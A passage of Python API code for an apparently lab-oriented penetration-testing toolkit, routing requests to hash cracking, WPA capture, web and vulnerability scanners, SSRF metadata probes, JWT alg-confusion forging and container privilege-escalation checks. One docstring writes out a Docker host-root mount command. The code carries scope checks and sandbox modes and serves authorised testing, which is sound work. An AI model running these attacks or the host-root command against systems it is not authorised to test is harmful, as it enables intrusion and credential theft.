    from services.container_fuzz import detect_surfaces

    target = str((req or {}).get("target") or "127.0.0.1")
    return detect_surfaces(target)


@router.post("/container_fuzz", response_model=ContainerFuzzResult)
def run_container_fuzz(
    req: ContainerFuzzRequest, background: BackgroundTasks
) -> ContainerFuzzResult:
    """LAB-ONLY: fuzz a container surface you own (Docker API, kubelet,
    containerd framing, or generic HTTP endpoints).

    Read-only GET shapes by default; `allow_mutating` adds POST shapes.
    Runs as a background job like /fuzz — poll `/api/container_fuzz/{id}`.
    """
    surface = (req.surface or "docker").strip().lower()
    if surface not in ("docker", "kubelet", "grpc", "http"):
        raise HTTPException(
            status_code=400, detail="surface must be docker|kubelet|grpc|http"
        )
    if surface in ("docker", "grpc") and (req.target or "").strip() not in (
        "127.0.0.1",
        "localhost",
        "::1",
    ):
        raise HTTPException(
            status_code=400,
            detail="docker/grpc fuzzing is local-only (unix socket)",
        )
    job_id = uuid.uuid4().hex[:12]
    job = {
        "id": job_id,
        "surface": surface,
        "target": req.target,
        "status": "running",
        "candidates": [],
        "created": datetime.now(UTC).isoformat(),
    }
    _cfuzz_jobs[job_id] = job
    background.add_task(_run_container_fuzz, job, req, surface)
    return ContainerFuzzResult(job_id=job_id, status="running")


def _run_container_fuzz(
    job: dict[str, Any], req: ContainerFuzzRequest, surface: str
) -> None:
    if job.get("status") == "queued":
        _update(job, status="running", message="container fuzzing")
    from services.container_fuzz import fuzz_surface

    try:
        result = fuzz_surface(
            surface,
            target=req.target,
            port=req.port,
            endpoints=req.endpoints,
            iterations=req.iterations,
            timeout=req.timeout,
            seed=req.seed,
            allow_mutating=req.allow_mutating,
            progress=lambda msg, pct: _update(job, message=msg, progress=pct),
        )
        job["candidates"] = result["candidates"]
        job["count"] = result["count"]
        job["stats"] = result["stats"]
        job["transport"] = result["transport"]
        _update(job, status="done", progress=100.0, message="container fuzz complete")
    except Exception as exc:  # pragma: no cover - defensive
        logger.exception("container fuzz job failed")
        _update(job, status="error", error=str(exc), message="container fuzz failed")


@router.get("/container_fuzz/{job_id}")
def container_fuzz_status(job_id: str) -> dict[str, Any]:
    job = _cfuzz_jobs.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="container fuzz job not found")
    return job


@router.post("/container_fuzz/{job_id}/abort")
def container_fuzz_abort(job_id: str) -> dict[str, Any]:
    job = _cfuzz_jobs.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="container fuzz job not found")
    job["status"] = "abort_requested"
    logger.info("[container_fuzz %s] abort requested", job_id)
    return {"status": "abort_requested"}


@router.post("/vulnleads")
def vuln_leads(req: VulnLeadsRequest) -> dict[str, Any]:
    """Scan discovered services for outdated / EOL / beta version leads."""
    from services.vulnleads import analyze_service

    msf = _get_msf()
    leads: list[dict] = []
    # pull hosts+services from the DB so we can inspect banners
    if msf is not None:
        try:
            ws = msf.current_workspace() or "default"
            for rec in msf.services(ws):
                if not _target_matches_svc(rec, req.target):
                    continue
                leads.extend(
                    analyze_service(
                        str(rec.get("host") or ""),
                        rec.get("name") or "",
                        rec.get("info") or "",
                    )
                )
        except Exception as exc:
            logger.warning("vulnleads failed: %s", exc)
    return {"target": req.target, "leads": leads, "count": len(leads)}


@router.get("/kev/check")
def kev_check(cve: str = "") -> dict[str, Any]:
    """KEV flag + EPSS for one CVE id (bundled snapshot, exact match)."""
    from services.kev import enrich

    if not cve.strip():
        raise HTTPException(status_code=400, detail="cve required")
    return enrich(cve)


@router.post("/kev/enrich")
def kev_enrich(body: dict[str, Any]) -> dict[str, Any]:
    """Batch KEV/EPSS enrichment for a CVE list (bundled snapshot)."""
    from services.kev import enrich_many

    cves = (body or {}).get("cves") or []
    if not isinstance(cves, list):
        raise HTTPException(status_code=400, detail="cves must be a list")
    return enrich_many([str(c) for c in cves])


@router.post("/kev/refresh")
def kev_refresh() -> dict[str, Any]:
    """Best-effort live refresh of the KEV/EPSS table (opt-in network)."""
    from services.kev import refresh

    return refresh()


def _target_matches_svc(rec: dict[str, Any], target: str) -> bool:
    import ipaddress

    try:
        net = ipaddress.ip_network(target, strict=False)
        return str(rec.get("host") or "") in {str(x) for x in net}  # pragma: no cover
    except ValueError:
        return str(rec.get("host") or "") == target or target in str(
            rec.get("host") or ""
        )


# ---- CTF / lab toolkit (opt-in) ------------------------------------------
# Read-only detectors (container escape, lateral map, DB interrogation) and
# explicitly-invoked scanners. Kept separate from the scan pipeline so a plain
# scan never triggers a web scan, hash crack or wireless capture.


@router.post("/zap", response_model=ZapResult)
def zap_scan_api(req: ZapRequest) -> ZapResult:
    """OWASP ZAP web-application scan (spider + active). Authorized web apps."""
    from services.zap import zap_scan

    return ZapResult(**zap_scan(req.target, mode=req.mode))


@router.post("/john", response_model=JohnResult)
def john_crack(req: JohnRequest) -> JohnResult:
    """Crack hashes with John the Ripper over a bounded set of formats."""
    from services.john import JohnRunner

    result = JohnRunner().crack_ctf_hashes(
        req.hashes,
        formats=req.formats,
        wordlist=req.wordlist,
        max_time_per_format=req.max_time_per_format,
    )
    return JohnResult(**result)


@router.post("/aircrack", response_model=AircrackResult)
def aircrack_assessment(req: AircrackRequest) -> AircrackResult:
    """Aircrack-ng wireless assessment: scan, capture, (optionally) crack."""
    from services.aircrack import AircrackRunner

    result = AircrackRunner().full_wpa_assessment(
        req.interface,
        req.target_essid,
        req.wordlist,
        capture_duration=req.capture_duration,
    )
    result.setdefault("interface", req.interface)
    return AircrackResult(**result)


@router.post("/tshark/pcap", response_model=TsharkResult)
def tshark_pcap_analysis(req: TsharkRequest) -> TsharkResult:
    """Full pcap analysis: flows, credentials, anomalies, extracted files."""
    from services.tshark import TsharkRunner

    if not req.pcap_file:
        raise HTTPException(status_code=400, detail="pcap_file required")
    return TsharkResult(**TsharkRunner().full_pcap_analysis(req.pcap_file))


@router.post("/tshark/live", response_model=TsharkResult)
def tshark_live_capture(req: TsharkRequest) -> TsharkResult:
    """Capture live traffic on an interface, then analyze it."""
    from services.tshark import TsharkRunner

    if not req.interface:
        raise HTTPException(status_code=400, detail="interface required")
    result = TsharkRunner().live_capture_analysis(
        req.interface, req.duration, req.filter
    )
    return TsharkResult(**result)


@router.post("/nmap/nse", response_model=NmapNSEResult)
def nmap_nse_scan(req: NmapNSERequest) -> NmapNSEResult:
    """Nmap with NSE vulnerability scripts (vuln/auth/default by default).

    Explicit run only: nothing suggests or fires scripts on its own. Use
    `GET /api/nse/suggest` first to pick scripts for a fingerprinted service.
    """
    from services.toolkit import ToolkitRunner

    argv = ["nmap", "-sV", "-sC", "--script", req.scripts, f"-{req.timing}"]
    if req.ports:
        argv += ["-p", req.ports]
    argv.append(req.target)
    out = ToolkitRunner().run_tool("nmap_nse", argv, timeout=600)
    return NmapNSEResult(target=req.target, tool=out)


@router.post("/tls/fingerprint", response_model=TlsFingerprintResult)
def tls_fingerprint_api(req: TlsFingerprintRequest) -> TlsFingerprintResult:
    """Active TLS fingerprint of one host you own (opt-in).

    Handshake inventory (version/cipher/cert) + exact-match watchlist and
    heuristic C2 leads. Sandbox returns a canned fingerprint.
    """
    from services import sandbox as sandbox_mode
    from services.tls_fingerprint import sandbox_scan, scan_host

    if sandbox_mode.enabled():
        return TlsFingerprintResult(**sandbox_scan(req.target))
    return TlsFingerprintResult(
        host=req.target,
        **{
            k: v
            for k, v in scan_host(
                req.target,
                ports=req.ports,
                timeout=req.timeout,
                watchlist=req.watchlist,
            ).items()
            if k != "host"
        },
    )


@router.post("/tls/inventory", response_model=TlsInventoryResult)
def tls_inventory_api(req: TlsInventoryRequest) -> TlsInventoryResult:
    """TLS cert inventory over host[:port] targets you own (opt-in).

    Expiry (<30d), expired, self-signed and weak-crypto leads, ledgered
    as vulns with `engagement_id` (scope-enforced). Sandbox is canned.
    """
    from services import sandbox as sandbox_mode
    from services.cert_inventory import inventory, sandbox_inventory

    if sandbox_mode.enabled():
        result = sandbox_inventory(req.targets)
    else:
        result = inventory(req.targets, timeout=req.timeout, watchlist=req.watchlist)
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            from fastapi import HTTPException

            raise HTTPException(status_code=404, detail="engagement not found")
        for entry in result.get("entries", []):
            if not entry.get("ok") or not entry.get("leads"):
                continue
            for lead in entry["leads"]:
                try:
                    ingested += store.record_vuln(
                        req.engagement_id,
                        entry["host"],
                        {
                            "name": f"TLS: {lead['lead']}",
                            "severity": lead["level"],
                            "cwe": "CWE-327",
                            "module": "tls-inventory",
                            "reference": entry.get("fingerprint", ""),
                        },
                    )
                except ScopeError:
                    if entry["host"] not in skipped:
                        skipped.append(entry["host"])
    return TlsInventoryResult(
        **{**result, "ingested": ingested, "skipped_out_of_scope": skipped}
    )


@router.post("/tls/inventory/digest")
def tls_inventory_digest_api(req: TlsInventoryDigestRequest) -> dict[str, Any]:
    """Offline Markdown digest of a saved TLS certificate inventory.

    Accepts the saved ``POST /api/tls/inventory`` result, a bare entry list,
    raw JSON text, a content envelope or ``None`` and returns a bounded,
    pastable Markdown handoff with whitelisted certificate/lead rows. No live
    handshake, store write, clock read or credential material is involved.
    """
    from services.cert_inventory import (
        INVENTORY_DIGEST_FILENAME,
        build_inventory_digest,
        render_inventory_digest,
    )

    try:
        report = build_inventory_digest(req.inventory, label=req.label)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return {
        "fmt": "md",
        "markdown": render_inventory_digest(report),
        "filename": INVENTORY_DIGEST_FILENAME,
        "label": report["label"],
        "count": report["count"],
        "hosts": report["hosts"],
        "ok": report["ok"],
        "failed": report["failed"],
        "lead_count": report["lead_count"],
        "lead_levels": report["lead_levels"],
        "self_signed": report["self_signed"],
        "returned": report["returned"],
        "truncated": report["truncated"],
        "skipped_rows": report["skipped_rows"],
        "read_only": True,
    }


@router.get("/cpe/correlate")
def cpe_correlate(
    service: str = "",
    product: str = "",
    version: str = "",
    vendor: str = "",
) -> dict[str, Any]:
    """Banner fields → CPE 2.3 → banner-aware CVE matches (offline).

    Reuses the scan pipeline's version-checked matcher, so the CVE list is
    identical for the same fingerprint and a patched version is not flagged
    with an old backdoor CVE.
    """
    from services.cpe import correlate

    if not (service.strip() or product.strip()):
        raise HTTPException(status_code=400, detail="service or product required")
    return correlate(
        service=service or None,
        product=product or None,
        version=version or None,
        vendor=vendor or None,
    )


@router.get("/nse/suggest")
def nse_suggest(service: str = "", product: str = "") -> dict[str, Any]:
    """Suggest NSE scripts for a fingerprinted service (offline, read-only)."""
    from services.nse_suggest import suggest

    return suggest(service, product)


@router.get("/nse/services")
def nse_services() -> dict[str, Any]:
    """Service names with curated NSE suggestions."""
    from services.nse_suggest import services_covered

    covered = services_covered()
    return {"services": covered, "count": len(covered)}


@router.get("/intel/formats")
def intel_formats() -> dict[str, Any]:
    """Accepted BYO intel shapes (no API keys involved)."""
    return {
        "sources": ["auto", "shodan", "censys", "generic"],
        "notes": "paste your own Shodan/Censys export JSON; hosts outside the engagement scope are skipped",
    }


@router.post("/intel/import")
def intel_import(body: dict[str, Any]) -> dict[str, Any]:
    """Import operator-supplied Shodan/Censys JSON as engagement leads."""
    from routers.engagement import get_store
    from services.intel_import import ledger, normalize

    engagement_id = str((body or {}).get("engagement_id") or "").strip()
    if not engagement_id:
        raise HTTPException(status_code=400, detail="engagement_id required")
    store = get_store()
    if not store.get_engagement(engagement_id):
        raise HTTPException(status_code=404, detail="engagement not found")
    try:
        rows = normalize(
            str((body or {}).get("source") or "auto"), (body or {}).get("data")
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    if not rows:
        return {
            "engagement_id": engagement_id,
            "rows": 0,
            "recorded": 0,
            "skipped_out_of_scope": [],
        }
    try:
        out = ledger(store, engagement_id, rows)
    except ValueError as exc:
        raise HTTPException(status_code=404, detail=str(exc)) from exc
    return {"engagement_id": engagement_id, **out}


@router.post("/nikto", response_model=NiktoResult)
def nikto_scan_api(req: NiktoRequest) -> NiktoResult:
    """Standalone nikto web scan (also runs inside deepattack/autopilot)."""
    from services.toolkit import ToolkitRunner

    if not (req.target or "").strip():
        raise HTTPException(status_code=400, detail="target required")
    argv = ["nikto", "-host", req.target, "-maxtime", f"{max(1, req.maxtime)}s"]
    if (req.tuning or "").strip():
        argv += ["-Tuning", req.tuning.strip()]
    out = ToolkitRunner().run_tool("nikto", argv, timeout=900)
    return NiktoResult(target=req.target, tool=out)


@router.post("/gobuster", response_model=GobusterResult)
def gobuster_scan_api(req: GobusterRequest) -> GobusterResult:
    """Standalone gobuster content discovery (also runs inside deepattack)."""
    from services.toolkit import COMMON_WORDLIST, ToolkitRunner

    if not (req.target or "").strip():
        raise HTTPException(status_code=400, detail="target required")
    mode = (req.mode or "dir").strip().lower()
    if mode not in ("dir", "dns", "vhost", "fuzz"):
        raise HTTPException(status_code=400, detail="mode must be dir|dns|vhost|fuzz")
    argv = [
        "gobuster",
        mode,
        "-u" if mode in ("dir", "vhost", "fuzz") else "-d",
        req.target,
        "-w",
        (req.wordlist or "").strip() or COMMON_WORDLIST,
        "-t",
        str(max(1, req.threads)),
        "-q",
    ]
    if (req.extensions or "").strip() and mode in ("dir", "fuzz"):
        argv += ["-x", req.extensions.strip()]
    out = ToolkitRunner().run_tool("gobuster", argv, timeout=900)
    return GobusterResult(target=req.target, tool=out)


def _web_enum_scope(engagement_id: str | None, host: str) -> Any:
    """Resolve an engagement and refuse an out-of-scope target before running."""
    if not engagement_id:
        return None
    from routers.engagement import get_store

    store = get_store()
    if not store.get_engagement(engagement_id):
        raise HTTPException(status_code=404, detail="engagement not found")
    if not store.in_scope(engagement_id, host):
        raise HTTPException(
            status_code=403,
            detail=(
                f"{host} is outside the authorized scope of engagement "
                f"{engagement_id}"
            ),
        )
    return store


@router.post("/ffuf", response_model=FfufResult)
def ffuf_api(req: FfufRequest) -> FfufResult:
    """Standalone ffuf content discovery (opt-in, scope-checked).

    Uses the curated bundled wordlist by default. With `engagement_id` the
    target host must be in scope *before* ffuf runs, and discovered paths are
    ledgered as findings (scope-enforced). Sandbox returns canned results.
    """
    from services import sandbox as sandbox_mode
    from services.engagement import ScopeError
    from services.web_enum import (
        normalize_target,
        run_ffuf,
        sandbox_ffuf,
        to_ledger_ffuf,
    )

    try:
        base, host = normalize_target(req.target)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    store = _web_enum_scope(req.engagement_id, host)
    if sandbox_mode.enabled():
        result = sandbox_ffuf(base)
    else:
        result = run_ffuf(
            base,
            wordlist=req.wordlist,
            extensions=req.extensions,
            match_codes=req.match_codes,
            threads=req.threads,
        )
    ingested = 0
    skipped: list[str] = []
    if store is not None and req.engagement_id:
        for entry in to_ledger_ffuf(host, result):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except (ScopeError, ValueError):
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return FfufResult(
        **{**result, "ingested": ingested, "skipped_out_of_scope": skipped}
    )


@router.post("/wpscan", response_model=WpscanResult)
def wpscan_api(req: WpscanRequest) -> WpscanResult:
    """Standalone WPScan WordPress assessment (opt-in, scope-checked).

    Curated default enumeration (vulnerable plugins/themes + users), JSON
    output parsed into structured plugins/themes/users/findings. With
    `engagement_id` the target host must be in scope *before* WPScan runs,
    and findings are ledgered (scope-enforced). Sandbox returns canned results.
    """
    from services import sandbox as sandbox_mode
    from services.engagement import ScopeError
    from services.web_enum import (
        normalize_target,
        run_wpscan,
        sandbox_wpscan,
        to_ledger_wpscan,
    )

    try:
        base, host = normalize_target(req.target)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    store = _web_enum_scope(req.engagement_id, host)
    if sandbox_mode.enabled():
        result = sandbox_wpscan(base)
    else:
        result = run_wpscan(
            base,
            enumerate_categories=req.enumerate,
            threads=req.threads,
            plugins_detection=req.plugins_detection,
        )
    ingested = 0
    skipped: list[str] = []
    if store is not None and req.engagement_id:
        for entry in to_ledger_wpscan(host, result):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except (ScopeError, ValueError):
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return WpscanResult(
        **{**result, "ingested": ingested, "skipped_out_of_scope": skipped}
    )


@router.post("/container_escape", response_model=ContainerEscapeResult)
def container_escape_check() -> ContainerEscapeResult:
    """Detect container escape vectors (read-only; never auto-executes)."""
    from services.container_escape import ContainerEscape

    result = ContainerEscape().detect()
    # h4k is also aware of the host-side docker-group-to-root path
    # (labs/docker-group-to-root/): surface it alongside the in-container
    # vectors so the operator sees the full privilege surface in one place.
    try:
        from services.privesc import docker_group_report

        priv = docker_group_report()
        for vec in priv.get("vectors", []):
            if vec not in result["vectors"]:
                result["vectors"].append(vec)
    except Exception:
        pass
    return ContainerEscapeResult(**result)


@router.get("/privesc")
def privesc_check() -> dict[str, Any]:
    """Read-only privilege-surface report (docker-group-to-root awareness)."""
    from services.privesc import docker_group_report

    return docker_group_report()


@router.post("/privesc/suggest")
def privesc_suggest() -> dict[str, Any]:
    """linPEAS-style read-only checklist (no password, no writes, no payloads).

    Sandbox returns a canned checklist so demos and CI stay hermetic.
    """
    from services import sandbox as sandbox_mode
    from services.privesc_suggest import sandbox_suggest, suggest

    if sandbox_mode.enabled():
        return sandbox_suggest()
    return suggest()


@router.post("/privesc/try-docker-group")
def privesc_try() -> dict[str, Any]:
    """OPT-IN safe try: prove host-root read via a read-only mount.

    Runs `docker run --rm -v /:/host:ro` + `ls /host/root` only — never
    writes, never execs on the host. Disabled in sandbox mode.
    """
    from services.privesc import try_docker_group_read

    return try_docker_group_read()


@router.post("/privesc/try-userns")
def privesc_try_userns() -> dict[str, Any]:
    """OPT-IN safe try: prove uid 0 via unshare userns (no sudo, no docker).

    Runs `unshare -Urm id` only. Creates nothing, touches no daemon.
    Disabled in sandbox mode. Note: namespace root, not host root.
    """
    from services.privesc import try_userns_root

    return try_userns_root()


@router.get("/privesc/host-audit")
def privesc_host_audit() -> dict[str, Any]:
    """Read-only host privesc audit: SUID, file caps, writable sensitive.

    Uses no sudo and never touches docker. Returns either a concrete
    host-root vector or an explicit no-vector verdict for the scope.
    """
    from services.privesc import host_privesc_audit

    return host_privesc_audit()


@router.post("/spider", response_model=SpiderResult)
def spider_crawl_api(req: SpiderRequest) -> SpiderResult:
    """Depth-bounded same-origin web crawl with optional auth (opt-in).

    Only the target's own host:port is ever fetched; off-origin links are
    reported as external. `engagement_id` records discovered in-scope hosts
    in that engagement (scope-enforced ledger).
    """
    from urllib.parse import urlparse

    from services import sandbox as sandbox_mode
    from services.dast_spider import crawl, sandbox_crawl

    if sandbox_mode.enabled():
        result = sandbox_crawl(req.target)
    else:
        result = crawl(
            req.target,
            max_depth=req.max_depth,
            max_pages=req.max_pages,
            auth_header=req.auth_header,
            auth_cookie=req.auth_cookie,
        )
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            from fastapi import HTTPException

            raise HTTPException(status_code=404, detail="engagement not found")
        hosts = {urlparse(p["url"]).hostname or "" for p in result.get("pages", [])}
        hosts |= {
            urlparse(f.get("action", "")).hostname or ""
            for f in result.get("forms", [])
        }
        for host in sorted(h for h in hosts if h):
            try:
                store.upsert_asset(req.engagement_id, host)
                ingested += 1
            except ScopeError:
                skipped.append(host)
    return SpiderResult(
        **{
            **result,
            "target": req.target,
            "ingested_assets": ingested,
            "skipped_out_of_scope": sorted(set(skipped)),
        }
    )


@router.post("/nuclei", response_model=NucleiResult)
def nuclei_scan_api(req: NucleiRequest) -> NucleiResult:
    """Fast template-based vulnerability scan with nuclei (opt-in).

    `offline=True` runs only the bundled templates. `engagement_id` records
    findings as vulns in that engagement (scope-enforced ledger).
    """
    from services import sandbox as sandbox_mode
    from services.nuclei import nuclei_scan, sandbox_result, to_ledger

    if sandbox_mode.enabled():
        result = sandbox_result(req.target)
    else:
        result = nuclei_scan(
            req.target,
            templates=req.templates,
            severity=req.severity,
            offline=req.offline,
            **req.options,
        )
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            from fastapi import HTTPException

            raise HTTPException(status_code=404, detail="engagement not found")
        for entry in to_ledger(req.target, result.get("findings") or []):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except ScopeError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return NucleiResult(
        **{
            **result,
            "target": req.target,
            "ingested": ingested,
            "skipped_out_of_scope": skipped,
        }
    )


@router.post("/kubelet/audit", response_model=KubeletAuditResult)
def kubelet_audit_api(req: KubeletAuditRequest) -> KubeletAuditResult:
    """Audit one kubelet for unauth exposure (read-only GETs, explicit).

    `engagement_id` ledgers findings as vulns on the audited host
    (scope-enforced). Sandbox returns canned findings without opening
    any socket.
    """
    from services import sandbox as sandbox_mode
    from services.kubelet_audit import KubeletAuditor, sandbox_result, to_ledger

    try:
        auditor = KubeletAuditor(req.host, req.port)
        if sandbox_mode.enabled():
            result = sandbox_result(auditor.host, auditor.port)
        else:
            result = auditor.audit()
    except ValueError as exc:
        from fastapi import HTTPException

        raise HTTPException(status_code=400, detail=str(exc)) from exc
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from fastapi import HTTPException
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        for entry in to_ledger(
            result.get("host", ""),
            result.get("port", 10250),
            result.get("findings") or [],
        ):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except ScopeError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return KubeletAuditResult(
        **{
            **result,
            "ingested": ingested,
            "skipped_out_of_scope": skipped,
        }
    )


@router.post("/docker/guard", response_model=DockerGuardResult)
def docker_guard_api(req: DockerGuardRequest) -> DockerGuardResult:
    """Audit container-runtime exposure and pair it with hardening policy.

    With no `snapshot` this stats well-known daemon socket paths, checks the
    process group ids and reads `DOCKER_HOST` (read-only; no daemon call, no
    container run). A supplied `snapshot` audits that structure instead, which
    keeps reviews of another machine deterministic. `engagement_id` ledgers
    findings as vulns on `host` (scope-enforced). Sandbox returns canned data.
    """
    from services import sandbox as sandbox_mode
    from services.docker_guard import (
        analyze,
        collect_snapshot,
        normalize_snapshot,
        sandbox_result,
        to_ledger,
    )

    host = (req.host or "127.0.0.1").strip() or "127.0.0.1"
    snapshot = None
    if req.snapshot is not None:
        try:
            snapshot = normalize_snapshot(req.snapshot)
        except ValueError as exc:
            from fastapi import HTTPException

            raise HTTPException(status_code=400, detail=str(exc)) from exc
    if sandbox_mode.enabled():
        result = sandbox_result()
    else:
        result = analyze(snapshot if snapshot is not None else collect_snapshot())
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from fastapi import HTTPException
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        for entry in to_ledger(host, result):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except ScopeError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return DockerGuardResult(
        **{
            **result,
            "host": host,
            "ingested": ingested,
            "skipped_out_of_scope": skipped,
        }
    )


@router.post("/rbac/audit", response_model=RbacAuditResult)
def rbac_audit_api(req: RbacAuditRequest) -> RbacAuditResult:
    """Audit pasted K8s RBAC manifests for over-permissive grants.

    Offline analysis only — nothing contacts a cluster. `host` labels the
    ledger entry. `engagement_id` ledgers findings as vulns on that host
    (scope-enforced). Sandbox returns canned findings.
    """
    from services import sandbox as sandbox_mode
    from services.rbac_audit import audit_documents, sandbox_result, to_ledger

    try:
        if not req.documents:
            raise ValueError("documents required (paste Role/ClusterRole YAML)")
        result = (
            sandbox_result()
            if sandbox_mode.enabled()
            else audit_documents(req.documents)
        )
    except ValueError as exc:
        from fastapi import HTTPException

        raise HTTPException(status_code=400, detail=str(exc)) from exc
    host = (req.host or "127.0.0.1").strip() or "127.0.0.1"
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from fastapi import HTTPException
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        for entry in to_ledger(host, result.get("findings") or []):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except ScopeError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return RbacAuditResult(
        **{
            **result,
            "host": host,
            "ingested": ingested,
            "skipped_out_of_scope": skipped,
        }
    )


@router.post("/ssrf/probe", response_model=SsrfProbeResult)
def ssrf_probe_api(req: SsrfProbeRequest) -> SsrfProbeResult:
    """Probe one URL-fetching endpoint with cloud metadata payloads.

    Opt-in and explicit: only the operator-supplied `target` is ever
    requested (baseline + one request per payload). `engagement_id`
    ledgers VULNERABLE probes as vulns on the target host
    (scope-enforced). Sandbox returns canned findings.
    """
    from services import sandbox as sandbox_mode
    from services.ssrf_pack import probe_target, sandbox_result, to_ledger

    try:
        target = (req.target or "").strip()
        if not target.startswith(("http://", "https://")):
            raise ValueError("target must be an http(s) URL you own")
        result = (
            sandbox_result(target)
            if sandbox_mode.enabled()
            else probe_target(
                target,
                param=req.param,
                method=req.method,
                payload_names=req.payloads,
            )
        )
    except ValueError as exc:
        from fastapi import HTTPException

        raise HTTPException(status_code=400, detail=str(exc)) from exc
    host = urllib.parse.urlsplit(result.get("target", "")).hostname or ""
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from fastapi import HTTPException
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        for entry in to_ledger(
            host, result.get("target", ""), result.get("probes") or []
        ):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except ScopeError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
            except ValueError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return SsrfProbeResult(
        **{
            **result,
            "ingested": ingested,
            "skipped_out_of_scope": skipped,
        }
    )


@router.post("/jwt/test", response_model=JwtTestResult)
def jwt_test_api(req: JwtTestRequest) -> JwtTestResult:
    """Audit a pasted JWT and optionally test alg-confusion live.

    Lab-only and explicit: offline audit (+ capped crack) always runs;
    with `url` + `authed_marker` the forged-token mutants are replayed
    at that endpoint. `engagement_id` ledgers findings as vulns on the
    URL host (or the labeled host for offline audits). Sandbox returns
    canned findings.
    """
    from services import sandbox as sandbox_mode
    from services.jwt_tester import (
        audit_token,
        confusion_test,
        sandbox_result,
        to_ledger,
    )

    token = (req.token or "").strip()
    if not token:
        raise HTTPException(status_code=400, detail="token required (paste a JWT)")
    from services.jwt_tester import decode_token

    try:
        decode_token(token)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    if sandbox_mode.enabled():
        result = sandbox_result(req.url)
        host = urllib.parse.urlsplit(result.get("url", "")).hostname or ""
    else:
        try:
            audit = audit_token(token, extra_secrets=req.wordlist, crack=req.crack)
        except ValueError as exc:
            raise HTTPException(status_code=400, detail=str(exc)) from exc
        findings = list(audit.get("findings", []))
        probes: list[dict[str, Any]] = []
        url = (req.url or "").strip()
        if url:
            if not url.startswith(("http://", "https://")):
                raise HTTPException(
                    status_code=400, detail="url must be an http(s) URL you own"
                )
            try:
                live = confusion_test(
                    url,
                    token,
                    authed_marker=req.authed_marker or "",
                    confusion_key=req.confusion_key or "",
                )
            except ValueError as exc:
                raise HTTPException(status_code=400, detail=str(exc)) from exc
            probes = live["probes"]
            findings.extend(live["findings"])
            if live.get("note") and not findings:
                pass
            result = {
                "url": url,
                "audit": {"alg": audit.get("alg"), "cracked": audit.get("cracked")},
                "probes": probes,
                "probe_count": len(probes),
                "findings": findings,
                "finding_count": len(findings),
                "clean": not findings,
                "note": live.get("note", ""),
            }
        else:
            result = {
                "url": "",
                "audit": {"alg": audit.get("alg"), "cracked": audit.get("cracked")},
                "probes": [],
                "probe_count": 0,
                "findings": findings,
                "finding_count": len(findings),
                "clean": not findings,
            }
        host = (
            urllib.parse.urlsplit(result.get("url", "")).hostname
            or (req.host or "127.0.0.1").strip()
            or "127.0.0.1"
        )
    ingested = 0
    skipped: list[str] = []
    if req.engagement_id:
        from routers.engagement import get_store
        from services.engagement import ScopeError

        store = get_store()
        if not store.get_engagement(req.engagement_id):
            raise HTTPException(status_code=404, detail="engagement not found")
        for entry in to_ledger(
            host, result.get("url", ""), result.get("findings") or []
        ):
            try:
                ingested += store.record_vuln(req.engagement_id, entry["host"], entry)
            except ScopeError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
            except ValueError:
                if entry["host"] not in skipped:
                    skipped.append(entry["host"])
    return JwtTestResult(
        **{
            **result,
            "ingested": ingested,
            "skipped_out_of_scope": skipped,
        }
    )


@router.post("/session/fuzz", response_model=SessionFuzzResult)
def session_fuzz_api(req: SessionFuzzRequest) -> SessionFuzzResult:
    """Triage header/cookie session-fuzz observations offline (#56).

    The baseline and mutation replays are operator-supplied; nothing is
    requested. With `engagement_id`, findings are ledgered on `host`
    scope-enforced; out-of-scope hosts are skipped and reported. Sandbox
    returns canned data.
    """
    from services import sandbox as sandbox_mode
    from services.session_fuzz import (
        analyze,
        sandbox_result,
        to_ledger as to_vuln_ledger,
    )

    if not req.probes:
        raise HTTPException(
            status_code=400,
            detail="at least one probe observation is required",
        )
